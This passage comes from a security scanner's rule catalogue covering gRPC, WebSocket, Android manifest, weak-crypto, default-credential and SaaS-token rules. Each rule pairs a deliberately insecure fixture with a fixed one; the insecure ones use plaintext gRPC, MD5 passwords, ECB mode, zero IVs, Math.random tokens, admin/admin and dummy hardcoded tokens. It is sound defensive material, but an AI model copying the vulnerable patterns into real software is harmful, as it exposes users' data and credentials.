**Safe example** ([`src/lib/rules/fixtures/grpc-go.safe.go`](../src/lib/rules/fixtures/grpc-go.safe.go)):

```go
package grpcservice

import (
	"google.golang.org/grpc"
	"google.golang.org/grpc/credentials"
)

func dialOrders(certFile string) (*grpc.ClientConn, error) {
	creds, err := credentials.NewClientTLSFromFile(certFile, "")
	if err != nil {
		return nil, err
	}
	return grpc.NewClient("orders.internal:443", grpc.WithTransportCredentials(creds))
}

func newOrdersServer(certFile string, keyFile string, authInterceptor grpc.UnaryServerInterceptor) (*grpc.Server, error) {
	creds, err := credentials.NewServerTLSFromFile(certFile, keyFile)
	if err != nil {
		return nil, err
	}
	return grpc.NewServer(
		grpc.Creds(creds),
		grpc.UnaryInterceptor(authInterceptor),
	), nil
... (truncated; see src/lib/rules/fixtures/grpc-go.safe.go)
```

### SEC_GRPC_SERVER_NO_TLS

**gRPC Server Configured Without TLS Credentials**

Flags gRPC servers binding plaintext listeners (`add_insecure_port`, `grpc.NewServer()` without `grpc.Creds`, `ServerBuilder.forPort` without `useTransportSecurity`/`TlsServerCredentials`, `ServerCredentials.createInsecure()`).

- **CWE:** `CWE-319`
- **Severity:** `HIGH`
- **Languages:** Python (grpc / grpcio / grpc.aio), Go (google.golang.org/grpc), Java (io.grpc ServerBuilder / NettyServerBuilder / Grpc), Node.js / TypeScript (@grpc/grpc-js / grpc)
- **Disable:** `disabledRules: ["SEC_GRPC_SERVER_NO_TLS"]` (family flag: `grpcRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/grpc-java.vulnerable.java`](../src/lib/rules/fixtures/grpc-java.vulnerable.java)):

```java
import io.grpc.ManagedChannel;
import io.grpc.ManagedChannelBuilder;
import io.grpc.Server;
import io.grpc.ServerBuilder;

public class BillingGrpcConfig {
  public ManagedChannel createChannel() {
    return ManagedChannelBuilder.forAddress("billing.internal", 50051)
        .usePlaintext()
        .build();
  }

  public Server createServer() {
    return ServerBuilder.forPort(9090)
        .build();
  }
}
```

**Safe example** ([`src/lib/rules/fixtures/grpc-java.safe.java`](../src/lib/rules/fixtures/grpc-java.safe.java)):

```java
import io.grpc.ManagedChannel;
import io.grpc.ManagedChannelBuilder;
import io.grpc.Server;
import io.grpc.ServerBuilder;
import io.grpc.ServerInterceptor;
import java.io.File;

public class BillingGrpcConfig {
  public ManagedChannel createChannel() {
    return ManagedChannelBuilder.forAddress("billing.internal", 443)
        .useTransportSecurity()
        .build();
  }

  public Server createServer(File certChain, File privateKey, ServerInterceptor authInterceptor) {
    return ServerBuilder.forPort(443)
        .useTransportSecurity(certChain, privateKey)
        .intercept(authInterceptor)
        .build();
  }
}
```

### SEC_GRPC_NO_AUTH_INTERCEPTOR

**gRPC Server Missing Authentication Interceptor**

Flags gRPC servers constructed without authentication interceptors (`interceptors=[...]` in Python, `UnaryInterceptor`/`ChainUnaryInterceptor` in Go, `.intercept(...)` in Java, or server interceptor / metadata authorization checks in Node.js).

- **CWE:** `CWE-306`
- **Severity:** `MEDIUM`
- **Languages:** Python (grpc / grpcio / grpc.aio), Go (google.golang.org/grpc), Java (io.grpc ServerBuilder / NettyServerBuilder / Grpc), Node.js / TypeScript (@grpc/grpc-js / grpc)
- **Disable:** `disabledRules: ["SEC_GRPC_NO_AUTH_INTERCEPTOR"]` (family flag: `grpcRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/grpc-python.vulnerable.py`](../src/lib/rules/fixtures/grpc-python.vulnerable.py)):

```python
import grpc
from concurrent import futures


def create_client():
    return grpc.insecure_channel("payments.internal:50051")


def serve():
    server = grpc.server(futures.ThreadPoolExecutor(max_workers=4))
    server.add_insecure_port("[::]:50051")
    return server
```

**Safe example** ([`src/lib/rules/fixtures/grpc-python.safe.py`](../src/lib/rules/fixtures/grpc-python.safe.py)):

```python
import grpc
from concurrent import futures


class AuthInterceptor(grpc.ServerInterceptor):
    def intercept_service(self, continuation, handler_call_details):
        return continuation(handler_call_details)


def create_client(ca_pem: bytes):
    creds = grpc.ssl_channel_credentials(root_certificates=ca_pem)
    return grpc.secure_channel("payments.internal:443", creds)


def serve(private_key_pem: bytes, cert_chain_pem: bytes):
    server_creds = grpc.ssl_server_credentials([(private_key_pem, cert_chain_pem)])
    server = grpc.server(
        futures.ThreadPoolExecutor(max_workers=4),
        interceptors=[AuthInterceptor()],
    )
    server.add_secure_port("[::]:443", server_creds)
    return server
```

### SEC_WS_NODE_NO_ORIGIN_OR_AUTH

**Node.js WebSocket Server Missing Origin Allowlist or Connect Authentication**

Flags `ws`, `socket.io`, and `uWebSockets.js` servers that accept WebSocket upgrades without validating both an explicit `Origin`/CORS allowlist and connect authentication, recommending `verifyClient`/`io.use`/`upgrade` remediation snippets.

- **CWE:** `CWE-1385`
- **Severity:** `HIGH`
- **Languages:** TypeScript / JavaScript (ws, socket.io, uWebSockets.js)
- **Disable:** `disabledRules: ["SEC_WS_NODE_NO_ORIGIN_OR_AUTH"]` (family flag: `websocketRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/websocket-ws.vulnerable.ts`](../src/lib/rules/fixtures/websocket-ws.vulnerable.ts)):

```typescript
import { WebSocketServer } from "ws";

export const wss = new WebSocketServer({ port: 8080 });

wss.on("connection", (socket) => {
  socket.send("connected");
});
```

**Safe example** ([`src/lib/rules/fixtures/websocket-ws.safe.ts`](../src/lib/rules/fixtures/websocket-ws.safe.ts)):

```typescript
import { WebSocketServer } from "ws";

const ALLOWED_ORIGINS = new Set(["https://app.example.com"]);

function verifyJwtToken(token: string | undefined): boolean {
  return Boolean(token && token.startsWith("valid."));
}

export const wss = new WebSocketServer({
  port: 8080,
  verifyClient: ({ origin, req }, done) => {
    if (!origin || !ALLOWED_ORIGINS.has(origin)) {
      return done(false, 403, "Forbidden origin");
    }
    const token =
      new URL(req.url ?? "", "https://localhost").searchParams.get("token") ?? undefined;
    return done(verifyJwtToken(token), 401, "Unauthorized");
  },
});
```

### SEC_WS_PYTHON_NO_ORIGIN_OR_AUTH

**Python WebSocket Route Missing Origin Validation or Connect Authentication**

Flags FastAPI WebSocket routes and Django Channels consumers accepting connections without checking `Origin` against an allowlist and validating session/token authentication.

- **CWE:** `CWE-1385`
- **Severity:** `HIGH`
- **Languages:** Python (FastAPI, Starlette, Django Channels)
- **Disable:** `disabledRules: ["SEC_WS_PYTHON_NO_ORIGIN_OR_AUTH"]` (family flag: `websocketRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/websocket-fastapi.vulnerable.py`](../src/lib/rules/fixtures/websocket-fastapi.vulnerable.py)):

```python
from fastapi import FastAPI, WebSocket

app = FastAPI()


@app.websocket("/ws/notifications")
async def notifications_ws(websocket: WebSocket):
    await websocket.accept()
    await websocket.send_text("connected")
```

**Safe example** ([`src/lib/rules/fixtures/websocket-fastapi.safe.py`](../src/lib/rules/fixtures/websocket-fastapi.safe.py)):

```python
from fastapi import FastAPI, Query, WebSocket, status

app = FastAPI()
ALLOWED_ORIGINS = {"https://app.example.com"}


def verify_session_token(token: str) -> bool:
    return bool(token)


@app.websocket("/ws/notifications")
async def notifications_ws(websocket: WebSocket, token: str = Query(...)):
    origin = websocket.headers.get("origin")
    if origin not in ALLOWED_ORIGINS or not verify_session_token(token):
        await websocket.close(code=status.WS_1008_POLICY_VIOLATION)
        return
    await websocket.accept()
```

### SEC_ANDROID_MANIFEST_ALLOW_BACKUP

**AndroidManifest AllowBackup Enabled Without Backup Rules**

Flags `&lt;application android:allowBackup="true"&gt;` when neither `android:fullBackupContent` nor `android:dataExtractionRules` is configured, and recommends disabling backups or adding explicit XML exclusion rules.

- **CWE:** `CWE-926`
- **Severity:** `MEDIUM`
- **Languages:** AndroidManifest.xml
- **Disable:** `disabledRules: ["SEC_ANDROID_MANIFEST_ALLOW_BACKUP"]` (family flag: `androidManifestRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/android-manifest-allow-backup.vulnerable.xml`](../src/lib/rules/fixtures/android-manifest-allow-backup.vulnerable.xml)):

```xml
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="com.acme.app">
  <application
    android:name=".App"
    android:allowBackup="true" />
</manifest>
```

**Safe example** ([`src/lib/rules/fixtures/android-manifest-allow-backup.safe.xml`](../src/lib/rules/fixtures/android-manifest-allow-backup.safe.xml)):

```xml
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="com.acme.app">
  <application
    android:name=".App"
    android:allowBackup="true"
    android:fullBackupContent="@xml/backup_rules"
    android:dataExtractionRules="@xml/data_extraction_rules" />
</manifest>
```

### SEC_ANDROID_MANIFEST_EXPORTED_COMPONENT

**Exported Android Component Without Permission or Intent-Filter Justification**

Flags exported `&lt;activity&gt;`, `&lt;activity-alias&gt;`, `&lt;service&gt;`, or `&lt;receiver&gt;` elements (`android:exported="true"`) lacking an `android:permission` guard or `&lt;intent-filter&gt;` justification.

- **CWE:** `CWE-926`
- **Severity:** `HIGH`
- **Languages:** AndroidManifest.xml
- **Disable:** `disabledRules: ["SEC_ANDROID_MANIFEST_EXPORTED_COMPONENT"]` (family flag: `androidManifestRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/android-manifest-exported.vulnerable.xml`](../src/lib/rules/fixtures/android-manifest-exported.vulnerable.xml)):

```xml
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="com.acme.app">
  <application android:name=".App" android:allowBackup="false">
    <service
      android:name=".UnprotectedSyncService"
      android:exported="true" />
  </application>
</manifest>
```

**Safe example** ([`src/lib/rules/fixtures/android-manifest-exported.safe.xml`](../src/lib/rules/fixtures/android-manifest-exported.safe.xml)):

```xml
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="com.acme.app">
  <application android:name=".App" android:allowBackup="false">
    <activity
      android:name=".MainActivity"
      android:exported="true">
      <intent-filter>
        <action android:name="android.intent.action.MAIN" />
        <category android:name="android.intent.category.LAUNCHER" />
      </intent-filter>
    </activity>
    <service
      android:name=".ProtectedSyncService"
      android:permission="com.acme.app.permission.INTERNAL_SYNC"
      android:exported="true" />
    <receiver
      android:name=".InternalBootReceiver"
      android:exported="false" />
  </application>
</manifest>
```

## Cryptography & Secrets

### SEC_CRYPTO_WEAK_HASH

**Weak Hash Function (MD5 / SHA-1) in Security Context**

Flags MD5 or SHA-1 hashes used for passwords, tokens, API keys, or cryptographic signatures.

- **CWE:** `CWE-328`
- **Severity:** `HIGH`
- **Languages:** JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_CRYPTO_WEAK_HASH"]` (family flag: `weakCryptoRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/weak-crypto-js.vulnerable.ts`](../src/lib/rules/fixtures/weak-crypto-js.vulnerable.ts)):

```ts
import crypto from "node:crypto";

export function hashUserPassword(password: string) {
  return crypto.createHash("md5").update(password).digest("hex");
}

export function signWebhookSha1(payload: string, secret: string) {
  return crypto.createHmac("sha1", secret).update(payload).digest("hex");
}

export function encryptWithEcb(key: Buffer, plaintext: string) {
  const cipher = crypto.createCipheriv("aes-128-ecb", key, null);
  return Buffer.concat([cipher.update(plaintext, "utf8"), cipher.final()]);
}

export function encryptWithStaticIv(key: Buffer, plaintext: string) {
  const iv = Buffer.alloc(16, 0);
  const cipher = crypto.createCipheriv("aes-256-cbc", key, iv);
  return Buffer.concat([cipher.update(plaintext, "utf8"), cipher.final()]);
}

export function generatePasswordResetToken() {
  return Math.random().toString(36).slice(2) + Math.random().toString(36).slice(2);
}
... (truncated; see src/lib/rules/fixtures/weak-crypto-js.vulnerable.ts)
```

**Safe example** ([`src/lib/rules/fixtures/weak-crypto-js.safe.ts`](../src/lib/rules/fixtures/weak-crypto-js.safe.ts)):

```ts
import crypto from "node:crypto";

export function computeEtag(body: string) {
  return crypto.createHash("md5").update(body).digest("hex");
}

export function hashPasswordStrong(password: string, salt: Buffer) {
  return crypto.scryptSync(password, salt, 64).toString("hex");
}

export function encryptAesGcm(key: Buffer, plaintext: string) {
  const iv = crypto.randomBytes(12);
  const cipher = crypto.createCipheriv("aes-256-gcm", key, iv);
  return Buffer.concat([iv, cipher.update(plaintext, "utf8"), cipher.final(), cipher.getAuthTag()]);
}

export function shuffleUiItems<T>(items: T[]): T[] {
  return [...items].sort(() => Math.random() - 0.5);
}

export function generateSessionToken() {
  return crypto.randomBytes(32).toString("hex");
}

... (truncated; see src/lib/rules/fixtures/weak-crypto-js.safe.ts)
```

### SEC_CRYPTO_WEAK_CIPHER_OR_ECB

**Broken Cipher or ECB Mode (DES / 3DES / RC4)**

Detects DES, 3DES, RC4, deprecated crypto.createCipher(), or AES-ECB modes that leak plaintext patterns.

- **CWE:** `CWE-327`
- **Severity:** `CRITICAL`
- **Languages:** JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_CRYPTO_WEAK_CIPHER_OR_ECB"]` (family flag: `weakCryptoRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/weak-crypto-python.vulnerable.py`](../src/lib/rules/fixtures/weak-crypto-python.vulnerable.py)):

```python
import hashlib
import random
from Crypto.Cipher import AES
from Crypto.PublicKey import RSA


def hash_password(password: str) -> str:
    return hashlib.md5(password.encode("utf-8")).hexdigest()


def encrypt_ecb(key: bytes, data: bytes) -> bytes:
    cipher = AES.new(key, AES.MODE_ECB)
    return cipher.encrypt(data)


def encrypt_static_iv(key: bytes, data: bytes) -> bytes:
    iv = b"\x00" * 16
    cipher = AES.new(key, AES.MODE_CBC, iv)
    return cipher.encrypt(data)


def create_session_token() -> str:
    return "".join(str(random.randint(0, 9)) for _ in range(16))

... (truncated; see src/lib/rules/fixtures/weak-crypto-python.vulnerable.py)
```

**Safe example** ([`src/lib/rules/fixtures/weak-crypto-python.safe.py`](../src/lib/rules/fixtures/weak-crypto-python.safe.py)):

```python
import hashlib
import os
import random
import secrets
from Crypto.Cipher import AES
from Crypto.PublicKey import RSA


def compute_asset_checksum(blob: bytes) -> str:
    return hashlib.md5(blob).hexdigest()


def hash_password_scrypt(password: str, salt: bytes) -> bytes:
    return hashlib.scrypt(password.encode("utf-8"), salt=salt, n=16384, r=8, p=1)


def encrypt_aes_gcm(key: bytes, data: bytes) -> tuple[bytes, bytes, bytes]:
    nonce = os.urandom(12)
    cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
    ct, tag = cipher.encrypt_and_digest(data)
    return nonce, ct, tag


def shuffle_playlist(tracks: list[str]) -> list[str]:
... (truncated; see src/lib/rules/fixtures/weak-crypto-python.safe.py)
```

### SEC_CRYPTO_STATIC_IV

**Static or Zero-Filled Encryption IV / Nonce**

Detects hardcoded literal or zero-filled initialization vectors (IVs) or nonces passed to symmetric encryption routines.

- **CWE:** `CWE-329`
- **Severity:** `HIGH`
- **Languages:** JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_CRYPTO_STATIC_IV"]` (family flag: `weakCryptoRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/weak-crypto-js.vulnerable.ts`](../src/lib/rules/fixtures/weak-crypto-js.vulnerable.ts)):

```ts
import crypto from "node:crypto";

export function hashUserPassword(password: string) {
  return crypto.createHash("md5").update(password).digest("hex");
}

export function signWebhookSha1(payload: string, secret: string) {
  return crypto.createHmac("sha1", secret).update(payload).digest("hex");
}

export function encryptWithEcb(key: Buffer, plaintext: string) {
  const cipher = crypto.createCipheriv("aes-128-ecb", key, null);
  return Buffer.concat([cipher.update(plaintext, "utf8"), cipher.final()]);
}

export function encryptWithStaticIv(key: Buffer, plaintext: string) {
  const iv = Buffer.alloc(16, 0);
  const cipher = crypto.createCipheriv("aes-256-cbc", key, iv);
  return Buffer.concat([cipher.update(plaintext, "utf8"), cipher.final()]);
}

export function generatePasswordResetToken() {
  return Math.random().toString(36).slice(2) + Math.random().toString(36).slice(2);
}
... (truncated; see src/lib/rules/fixtures/weak-crypto-js.vulnerable.ts)
```

**Safe example** ([`src/lib/rules/fixtures/weak-crypto-js.safe.ts`](../src/lib/rules/fixtures/weak-crypto-js.safe.ts)):

```ts
import crypto from "node:crypto";

export function computeEtag(body: string) {
  return crypto.createHash("md5").update(body).digest("hex");
}

export function hashPasswordStrong(password: string, salt: Buffer) {
  return crypto.scryptSync(password, salt, 64).toString("hex");
}

export function encryptAesGcm(key: Buffer, plaintext: string) {
  const iv = crypto.randomBytes(12);
  const cipher = crypto.createCipheriv("aes-256-gcm", key, iv);
  return Buffer.concat([iv, cipher.update(plaintext, "utf8"), cipher.final(), cipher.getAuthTag()]);
}

export function shuffleUiItems<T>(items: T[]): T[] {
  return [...items].sort(() => Math.random() - 0.5);
}

export function generateSessionToken() {
  return crypto.randomBytes(32).toString("hex");
}

... (truncated; see src/lib/rules/fixtures/weak-crypto-js.safe.ts)
```

### SEC_CRYPTO_INSECURE_RANDOM

**Non-Cryptographic PRNG for Tokens or Secrets**

Flags Math.random() or Python random.* in token, session, OTP, password, or secret generation contexts.

- **CWE:** `CWE-338`
- **Severity:** `HIGH`
- **Languages:** JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_CRYPTO_INSECURE_RANDOM"]` (family flag: `weakCryptoRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/weak-crypto-python.vulnerable.py`](../src/lib/rules/fixtures/weak-crypto-python.vulnerable.py)):

```python
import hashlib
import random
from Crypto.Cipher import AES
from Crypto.PublicKey import RSA


def hash_password(password: str) -> str:
    return hashlib.md5(password.encode("utf-8")).hexdigest()


def encrypt_ecb(key: bytes, data: bytes) -> bytes:
    cipher = AES.new(key, AES.MODE_ECB)
    return cipher.encrypt(data)


def encrypt_static_iv(key: bytes, data: bytes) -> bytes:
    iv = b"\x00" * 16
    cipher = AES.new(key, AES.MODE_CBC, iv)
    return cipher.encrypt(data)


def create_session_token() -> str:
    return "".join(str(random.randint(0, 9)) for _ in range(16))

... (truncated; see src/lib/rules/fixtures/weak-crypto-python.vulnerable.py)
```

**Safe example** ([`src/lib/rules/fixtures/weak-crypto-python.safe.py`](../src/lib/rules/fixtures/weak-crypto-python.safe.py)):

```python
import hashlib
import os
import random
import secrets
from Crypto.Cipher import AES
from Crypto.PublicKey import RSA


def compute_asset_checksum(blob: bytes) -> str:
    return hashlib.md5(blob).hexdigest()


def hash_password_scrypt(password: str, salt: bytes) -> bytes:
    return hashlib.scrypt(password.encode("utf-8"), salt=salt, n=16384, r=8, p=1)


def encrypt_aes_gcm(key: bytes, data: bytes) -> tuple[bytes, bytes, bytes]:
    nonce = os.urandom(12)
    cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
    ct, tag = cipher.encrypt_and_digest(data)
    return nonce, ct, tag


def shuffle_playlist(tracks: list[str]) -> list[str]:
... (truncated; see src/lib/rules/fixtures/weak-crypto-python.safe.py)
```

### SEC_CRYPTO_WEAK_RSA_KEY

**Insufficient RSA Key Size (&lt; 2048 bits)**

Detects RSA key generation using modulus lengths below 2048 bits.

- **CWE:** `CWE-326`
- **Severity:** `HIGH`
- **Languages:** JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_CRYPTO_WEAK_RSA_KEY"]` (family flag: `weakCryptoRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/weak-crypto-js.vulnerable.ts`](../src/lib/rules/fixtures/weak-crypto-js.vulnerable.ts)):

```ts
import crypto from "node:crypto";

export function hashUserPassword(password: string) {
  return crypto.createHash("md5").update(password).digest("hex");
}

export function signWebhookSha1(payload: string, secret: string) {
  return crypto.createHmac("sha1", secret).update(payload).digest("hex");
}

export function encryptWithEcb(key: Buffer, plaintext: string) {
  const cipher = crypto.createCipheriv("aes-128-ecb", key, null);
  return Buffer.concat([cipher.update(plaintext, "utf8"), cipher.final()]);
}

export function encryptWithStaticIv(key: Buffer, plaintext: string) {
  const iv = Buffer.alloc(16, 0);
  const cipher = crypto.createCipheriv("aes-256-cbc", key, iv);
  return Buffer.concat([cipher.update(plaintext, "utf8"), cipher.final()]);
}

export function generatePasswordResetToken() {
  return Math.random().toString(36).slice(2) + Math.random().toString(36).slice(2);
}
... (truncated; see src/lib/rules/fixtures/weak-crypto-js.vulnerable.ts)
```

**Safe example** ([`src/lib/rules/fixtures/weak-crypto-js.safe.ts`](../src/lib/rules/fixtures/weak-crypto-js.safe.ts)):

```ts
import crypto from "node:crypto";

export function computeEtag(body: string) {
  return crypto.createHash("md5").update(body).digest("hex");
}

export function hashPasswordStrong(password: string, salt: Buffer) {
  return crypto.scryptSync(password, salt, 64).toString("hex");
}

export function encryptAesGcm(key: Buffer, plaintext: string) {
  const iv = crypto.randomBytes(12);
  const cipher = crypto.createCipheriv("aes-256-gcm", key, iv);
  return Buffer.concat([iv, cipher.update(plaintext, "utf8"), cipher.final(), cipher.getAuthTag()]);
}

export function shuffleUiItems<T>(items: T[]): T[] {
  return [...items].sort(() => Math.random() - 0.5);
}

export function generateSessionToken() {
  return crypto.randomBytes(32).toString("hex");
}

... (truncated; see src/lib/rules/fixtures/weak-crypto-js.safe.ts)
```

### SEC_DEFAULT_CREDENTIAL_PAIR

**Known Default Credential Pair**

Detects well-known default username/password pairs (such as admin/admin or postgres/postgres) committed outside example/test files.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Docker Compose, YAML, JSON, Environment Configs, SQL Seeds
- **Disable:** `disabledRules: ["SEC_DEFAULT_CREDENTIAL_PAIR"]` (family flag: `defaultCredentialRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/default-credential-rules.test.ts`](../src/lib/rules/default-credential-rules.test.ts)):

```yaml
services:
  db:
    environment:
      POSTGRES_USER: admin
      POSTGRES_PASSWORD: admin
```

**Safe example** ([`src/lib/rules/default-credential-rules.test.ts`](../src/lib/rules/default-credential-rules.test.ts)):

```yaml
services:
  db:
    environment:
      POSTGRES_USER: app_service
      POSTGRES_PASSWORD: ${DB_PASSWORD}
```

### SEC_WEAK_DEFAULT_PASSWORD

**Weak or Placeholder Password Literal**

Detects weak hardcoded credential literals (e.g. changeme, password123, secret) in non-example configuration files.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Docker Compose, YAML, JSON, CI Workflows, SQL Seeds
- **Disable:** `disabledRules: ["SEC_WEAK_DEFAULT_PASSWORD"]` (family flag: `defaultCredentialRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/default-credential-rules.test.ts`](../src/lib/rules/default-credential-rules.test.ts)):

```json
{
  "adminPassword": "changeme123"
}
```

**Safe example** ([`src/lib/rules/default-credential-rules.test.ts`](../src/lib/rules/default-credential-rules.test.ts)):

```ts
const adminPassword = process.env.ADMIN_PASSWORD;
```

### SEC_SAAS_ATLASSIAN_TOKEN

**Atlassian API Token**

Detects Atlassian API tokens (`ATATT...`, `ATLASSIAN_API_TOKEN`, `JIRA_API_TOKEN`) and links directly to Atlassian token revocation.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, JavaScript, TypeScript, Python, YAML
- **Disable:** `disabledRules: ["SEC_SAAS_ATLASSIAN_TOKEN"]` (family flag: `saasTokenRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/saas-tokens.vulnerable.env`](../src/lib/rules/fixtures/saas-tokens.vulnerable.env)):

```dotenv
ATLASSIAN_API_TOKEN=atlassian_prod_token_9988776655aabb
AIRTABLE_PAT=airtable_pat_prod_9988776655aabb
HUBSPOT_PRIVATE_APP_TOKEN=hubspot_private_app_prod_9988776655
SALESFORCE_CLIENT_SECRET=salesforce_oauth_secret_9988776655
AUTH0_CLIENT_SECRET=auth0_m2m_client_secret_9988776655aabb
OKTA_API_TOKEN=okta_ssws_api_token_prod_9988776655aabb
ZENDESK_API_TOKEN=zendesk_support_api_token_9988776655aabb
SHOPIFY_ACCESS_TOKEN=shopify_admin_api_token_9988776655aabb
NOTION_INTEGRATION_TOKEN=notion_internal_secret_9988776655aabb
```

**Safe example** ([`src/lib/rules/fixtures/saas-tokens.safe.env`](../src/lib/rules/fixtures/saas-tokens.safe.env)):

```dotenv
ATLASSIAN_EMAIL=ci-bot@example.com
ATLASSIAN_API_TOKEN=YOUR_TOKEN
AIRTABLE_BASE_ID=app1234567890abcd
AIRTABLE_PAT=${AIRTABLE_PAT}
HUBSPOT_PORTAL_ID=12345678
HUBSPOT_PRIVATE_APP_TOKEN=placeholder_hubspot_token
SALESFORCE_CLIENT_ID=3MVG9publicClientId1234567890
SALESFORCE_CLIENT_SECRET=${SALESFORCE_CLIENT_SECRET}
AUTH0_DOMAIN=example.us.auth0.com
AUTH0_CLIENT_ID=publicAuth0ClientId123456
AUTH0_CLIENT_SECRET=YOUR_AUTH0_SECRET
OKTA_ISSUER=https://example.okta.com/oauth2/default
OKTA_API_TOKEN=<OKTA_API_TOKEN>
ZENDESK_SUBDOMAIN=example-support
ZENDESK_API_TOKEN=YOUR_TOKEN
SHOPIFY_SHOP_DOMAIN=example-store.myshopify.com
SHOPIFY_ACCESS_TOKEN=test_token_placeholder_1234
NOTION_DATABASE_ID=11111111222233334444555566667777
NOTION_INTEGRATION_TOKEN=placeholder_notion_token_value
```

### SEC_SAAS_AIRTABLE_PAT

**Airtable Personal Access Token**

Detects Airtable personal access tokens (`pat...`) and key-context secrets with Airtable revocation link.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_SAAS_AIRTABLE_PAT"]` (family flag: `saasTokenRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/saas-tokens.vulnerable.env`](../src/lib/rules/fixtures/saas-tokens.vulnerable.env)):

```dotenv
ATLASSIAN_API_TOKEN=atlassian_prod_token_9988776655aabb
AIRTABLE_PAT=airtable_pat_prod_9988776655aabb
HUBSPOT_PRIVATE_APP_TOKEN=hubspot_private_app_prod_9988776655
SALESFORCE_CLIENT_SECRET=salesforce_oauth_secret_9988776655
AUTH0_CLIENT_SECRET=auth0_m2m_client_secret_9988776655aabb
OKTA_API_TOKEN=okta_ssws_api_token_prod_9988776655aabb
ZENDESK_API_TOKEN=zendesk_support_api_token_9988776655aabb
SHOPIFY_ACCESS_TOKEN=shopify_admin_api_token_9988776655aabb
NOTION_INTEGRATION_TOKEN=notion_internal_secret_9988776655aabb
```

**Safe example** ([`src/lib/rules/fixtures/saas-tokens.safe.env`](../src/lib/rules/fixtures/saas-tokens.safe.env)):

```dotenv
ATLASSIAN_EMAIL=ci-bot@example.com
ATLASSIAN_API_TOKEN=YOUR_TOKEN
AIRTABLE_BASE_ID=app1234567890abcd
AIRTABLE_PAT=${AIRTABLE_PAT}
HUBSPOT_PORTAL_ID=12345678
HUBSPOT_PRIVATE_APP_TOKEN=placeholder_hubspot_token
SALESFORCE_CLIENT_ID=3MVG9publicClientId1234567890
SALESFORCE_CLIENT_SECRET=${SALESFORCE_CLIENT_SECRET}
AUTH0_DOMAIN=example.us.auth0.com
AUTH0_CLIENT_ID=publicAuth0ClientId123456
AUTH0_CLIENT_SECRET=YOUR_AUTH0_SECRET
OKTA_ISSUER=https://example.okta.com/oauth2/default
OKTA_API_TOKEN=<OKTA_API_TOKEN>
ZENDESK_SUBDOMAIN=example-support
ZENDESK_API_TOKEN=YOUR_TOKEN
SHOPIFY_SHOP_DOMAIN=example-store.myshopify.com
SHOPIFY_ACCESS_TOKEN=test_token_placeholder_1234
NOTION_DATABASE_ID=11111111222233334444555566667777
NOTION_INTEGRATION_TOKEN=placeholder_notion_token_value
```

### SEC_SAAS_HUBSPOT_TOKEN

**HubSpot Private App Token**

Detects HubSpot private app tokens (`pat-na1-...`) and key-context assignments with HubSpot revocation link.

- **CWE:** `CWE-798`
- **Severity:** `HIGH`
- **Languages:** Environment Config, JavaScript, TypeScript, Python
- **Disable:** `disabledRules: ["SEC_SAAS_HUBSPOT_TOKEN"]` (family flag: `saasTokenRulesEnabled: false`)

**Vulnerable example** ([`src/lib/rules/fixtures/saas-tokens.vulnerable.env`](../src/lib/rules/fixtures/saas-tokens.vulnerable.env)):

```dotenv
ATLASSIAN_API_TOKEN=atlassian_prod_token_9988776655aabb
AIRTABLE_PAT=airtable_pat_prod_9988776655aabb
HUBSPOT_PRIVATE_APP_TOKEN=hubspot_private_app_prod_9988776655
SALESFORCE_CLIENT_SECRET=salesforce_oauth_secret_9988776655
AUTH0_CLIENT_SECRET=auth0_m2m_client_secret_9988776655aabb
OKTA_API_TOKEN=okta_ssws_api_token_prod_9988776655aabb
ZENDESK_API_TOKEN=zendesk_support_api_token_9988776655aabb
SHOPIFY_ACCESS_TOKEN=shopify_admin_api_token_9988776655aabb
NOTION_INTEGRATION_TOKEN=notion_internal_secret_9988776655aabb
```

**Safe example** ([`src/lib/rules/fixtures/saas-tokens.safe.env`](../src/lib/rules/fixtures/saas-tokens.safe.env)):

```dotenv
ATLASSIAN_EMAIL=ci-bot@example.com
ATLASSIAN_API_TOKEN=YOUR_TOKEN
AIRTABLE_BASE_ID=app1234567890abcd
AIRTABLE_PAT=${AIRTABLE_PAT}
HUBSPOT_PORTAL_ID=12345678
HUBSPOT_PRIVATE_APP_TOKEN=placeholder_hubspot_token
SALESFORCE_CLIENT_ID=3MVG9publicClientId1234567890
SALESFORCE_CLIENT_SECRET=${SALESFORCE_CLIENT_SECRET}
AUTH0_DOMAIN=example.us.auth0.com
AUTH0_CLIENT_ID=publicAuth0ClientId123456
AUTH0_CLIENT_SECRET=YOUR_AUTH0_SECRET
OKTA_ISSUER=https://example.okta.com/oauth2/default
